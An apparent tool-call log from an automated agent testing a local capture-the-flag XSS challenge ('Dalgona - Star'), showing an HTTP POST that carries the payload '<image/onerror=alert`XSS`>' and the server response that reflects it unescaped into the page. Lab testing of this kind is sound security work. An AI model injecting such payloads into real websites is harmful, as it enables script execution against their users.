# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-2
- **Identifier**: test_image_tag_xss_payload
- **Call ID**: 3Id9gDRPDZa0Zw4PoJMdaSvUq87

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 1
https: "no"
max-body-size: 8192
method: GET
packet: "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32781\r\nContent-Type: application/x-www-form-urlencoded\r\nUser-Agent: Mozilla/5.0\r\n\r\nsolution={{PATH}}"
paths: <image/onerror=alert%60XSS%60>
redirect-times: 0
timeout: 20
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 1, Delay: 1.00s, Timeout: 20s
[info] Delay specified, forcing sequential execution (concurrent=1)
[info] Starting sequential batch requests...
[info] [1/1] <image/onerror=alert%60XSS%60> -> Status: 200, Size: 1047 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4230149920.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: <image/onerror=alert%60XSS%60>
Status: 200
Size: 1047 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 09:54:49 GMT
Content-Length: 1047


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss24.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=solution placeholder="Enter solution...">
                    <image/onerror=alert`XSS`>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      <image/onerror=alert%60XSS%60>                     200      1047      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
